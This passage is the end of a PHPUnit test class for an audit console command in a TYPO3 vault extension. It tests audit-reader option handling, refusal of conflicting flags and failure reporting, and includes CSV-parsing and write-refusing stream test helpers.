        $configuration = self::createStub(ExtensionConfigurationInterface::class);
        $configuration->method('getAuditorBeUserUid')->willReturn(3);
        $configuration->method('getAuditReaderBeUserUid')->willReturn(0);
        $actorContext = $this->createMock(TechnicalActorContextInterface::class);
        $actorContext->expects($this->never())->method('runAs');
        $this->auditLogService->expects($this->never())->method('query');

        $tester = new CommandTester($this->createCommandWith($configuration, $actorContext));

        self::assertSame(1, $tester->execute(['--as-audit-reader' => true]));
        self::assertStringContainsString(
            'No audit reader is configured. Set the nr_vault option "auditReaderBeUserUid"',
            $this->collapseWhitespace($tester->getDisplay()),
        );
    }

    /**
     * `--reset-anchor` is refused before the actor is entered, so neither the
     * actor lookup nor the permission check nor the reset runs.
     */
    #[Test]
    public function asAuditReaderWithResetAnchorIsRefusedBeforeTheActorIsEntered(): void
    {
        $configuration = self::createStub(ExtensionConfigurationInterface::class);
        $configuration->method('getAuditReaderBeUserUid')->willReturn(6);
        $actorContext = $this->createMock(TechnicalActorContextInterface::class);
        $actorContext->expects($this->never())->method('runAs');
        $this->anchorStore->expects($this->never())->method('reset');
        $this->auditLogService->expects($this->never())->method('log');

        $tester = new CommandTester($this->createCommandWith($configuration, $actorContext));

        self::assertSame(1, $tester->execute(['--as-audit-reader' => true, '--reset-anchor' => true, '--force' => true]));
        self::assertStringContainsString(
            '--as-audit-reader cannot be combined with --reset-anchor',
            $this->collapseWhitespace($tester->getDisplay()),
        );
    }

    /**
     * Resolving the actor reads the database; a failure there is a failed run
     * with the cause on screen, never an uncaught exception or an empty exit 0.
     */
    #[Test]
    public function anActorLookupFailureFailsTheRun(): void
    {
        $configuration = self::createStub(ExtensionConfigurationInterface::class);
        $configuration->method('getAuditReaderBeUserUid')->willReturn(6);
        $actorContext = self::createStub(TechnicalActorContextInterface::class);
        $actorContext->method('runAs')->willThrowException(new RuntimeException('database unavailable'));

        $tester = new CommandTester($this->createCommandWith($configuration, $actorContext));

        self::assertSame(1, $tester->execute(['--as-audit-reader' => true]));
        self::assertStringContainsString(
            'The audit log could not be read as the audit reader: database unavailable',
            $this->collapseWhitespace($tester->getDisplay()),
        );
    }

    /**
     * @param non-empty-list<array<string, int|string>> $rows
     */
    private function stubExport(array $rows): void
    {
        $uids = array_map(static fn (array $row): int => (int) $row['uid'], $rows);
        $this->chainExporter->method('select')->willReturn(new AuditChainExport(
            max($uids),
            count($rows),
            count($rows),
            min($uids),
            max($uids),
            null,
            null,
            $rows,
        ));
    }

    private function createCommandWith(
        ExtensionConfigurationInterface $configuration,
        TechnicalActorContextInterface $actorContext,
    ): VaultAuditCommand {
        return new VaultAuditCommand(
            $this->auditLogService,
            $this->anchorStore,
            $this->connectionPool,
            $this->accessControlService,
            $configuration,
            $actorContext,
            $this->chainExporter,
        );
    }

    private function createCommand(): VaultAuditCommand
    {
        return new VaultAuditCommand(
            $this->auditLogService,
            $this->anchorStore,
            $this->connectionPool,
            $this->accessControlService,
            self::createStub(ExtensionConfigurationInterface::class),
            self::createStub(TechnicalActorContextInterface::class),
            $this->chainExporter,
        );
    }

    /**
     * SymfonyStyle word-wraps its error block to the terminal width, so the
     * raw display carries line breaks in the middle of the sentence being
     * asserted. Collapsing runs of whitespace lets the tests pin the FULL
     * message instead of a fragment that survives the wrap.
     */
    private function createTempDir(): string
    {
        $dir = sys_get_temp_dir() . '/nr-vault-audit-export-' . bin2hex(random_bytes(6));
        mkdir($dir, 0o700);
        $this->tempPaths[] = $dir;

        return $dir;
    }

    private function normalizedDisplay(): string
    {
        return $this->collapseWhitespace($this->commandTester->getDisplay());
    }

    private function collapseWhitespace(string $display): string
    {
        return (string) preg_replace('/\s+/', ' ', $display);
    }

    /**
     * Parse CSV without PHP's proprietary backslash escaping (RFC 4180 only).
     *
     * @return array<int, array<int, string|null>>
     */
    private function parseCsvStrict(string $csv): array
    {
        $handle = fopen('php://memory', 'r+');
        self::assertIsResource($handle);
        // An export file starts with `#` metadata lines in front of the header.
        fwrite($handle, (string) preg_replace('/\A(?:#[^\n]*\n)+/', '', $csv));
        rewind($handle);

        $rows = [];
        while (($row = fgetcsv($handle, escape: '')) !== false) {
            $rows[] = $row;
        }

        fclose($handle);

        return $rows;
    }
}

/**
 * A write-only stream that accepts "# key: value" metadata lines and refuses
 * (returns false from stream_write()) the N-th CSV line after them. With
 * $refuseEverything it refuses every write, metadata lines included.
 *
 * @internal test helper
 */
final class CsvLineRefusingStream
{
    public const SCHEME = 'nrvaultcsvrefuse';

    public static bool $refuseEverything = false;

    public static int $failingCsvLine = 1;

    public static int $csvLines = 0;

    /** @var resource|null set by PHP when the wrapper is used */
    public $context;

    public function stream_open(): bool
    {
        return true;
    }

    public function stream_write(string $data): false|int
    {
        if (self::$refuseEverything) {
            return false;
        }

        if (str_starts_with($data, '# ')) {
            return strlen($data);
        }

        ++self::$csvLines;

        return self::$csvLines === self::$failingCsvLine ? false : strlen($data);
    }

    public function stream_close(): void
    {
        // Nothing to release: the stream holds no resource.
    }
}
